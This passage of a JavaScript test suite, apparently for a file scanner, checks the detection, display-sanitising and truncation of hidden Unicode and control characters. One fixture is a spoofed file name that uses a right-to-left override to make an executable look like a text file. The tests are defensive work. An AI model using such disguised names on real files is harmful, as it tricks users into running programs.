    makeFinding('hidden-character', 'warning', 'name', 1, control('U+007F')),
  ]);
  assert.deepStrictEqual(nameFindings('report.pdf'), []);
  await withTempDir(async (dir) => {
    const out = await scanFile(dir, 'invoice\u202etxt.exe', 'hello\n');
    assert.deepStrictEqual(out.result.findings.map((f) => [f.rule, f.place]),
      [['type-mismatch', 'file'], ['hidden-character', 'name']]);
  });
});

test('shownText replaces control and hidden characters and cuts at 80 characters', () => {
  assert.deepStrictEqual(shownText('a\u202eb\u0007c\ud800d'),
    { text: 'a\ufffdb\ufffdc\ufffdd', truncated: false });
  assert.deepStrictEqual(shownText('e\u009bf\u007fg\u0080h\u009fi'),
    { text: 'e\ufffdf\ufffdg\ufffdh\ufffdi', truncated: false });
  assert.deepStrictEqual(shownText('x'.repeat(80)), { text: 'x'.repeat(80), truncated: false });
  assert.deepStrictEqual(shownText('x'.repeat(100)), { text: 'x'.repeat(80), truncated: true });
  assert.deepStrictEqual(shownText('x'.repeat(79) + '\u{1f600}'),
    { text: 'x'.repeat(79), truncated: true });
});

test('the hidden characters are the Default_Ignorable_Code_Point ranges', () => {
  // The first and the last code point of each range, and the code points next to them.
  const inside = [0xad, 0x34f, 0x61c, 0x115f, 0x1160, 0x17b4, 0x17b5, 0x180b, 0x180f, 0x200b,
    0x200f, 0x202a, 0x202e, 0x2060, 0x2066, 0x2069, 0x206f, 0x3164, 0xfe00, 0xfe0f, 0xfeff,
    0xffa0, 0xfff0, 0xfff8, 0x1bca0, 0x1bca3, 0x1d173, 0x1d17a, 0xe0000, 0xe0001, 0xe0fff];
  const outside = [0x20, 0xa0, 0xac, 0xae, 0x34e, 0x350, 0x61b, 0x61d, 0x115e, 0x1161, 0x17b3,
    0x17b6, 0x180a, 0x1810, 0x200a, 0x2010, 0x2028, 0x2029, 0x2070, 0x3163, 0x3165, 0xfdff,
    0xfe10, 0xfefe, 0xff00, 0xff9f, 0xffa1, 0xffef, 0xfff9, 0xfffd, 0x1bc9f, 0x1bca4, 0x1d172,
    0x1d17b, 0xdffff, 0xe1000];
  for (const codePoint of inside) {
    assert.strictEqual(isHiddenCodePoint(codePoint), true, codePoint.toString(16));
  }
  for (const codePoint of outside) {
    assert.strictEqual(isHiddenCodePoint(codePoint), false, codePoint.toString(16));
  }
});
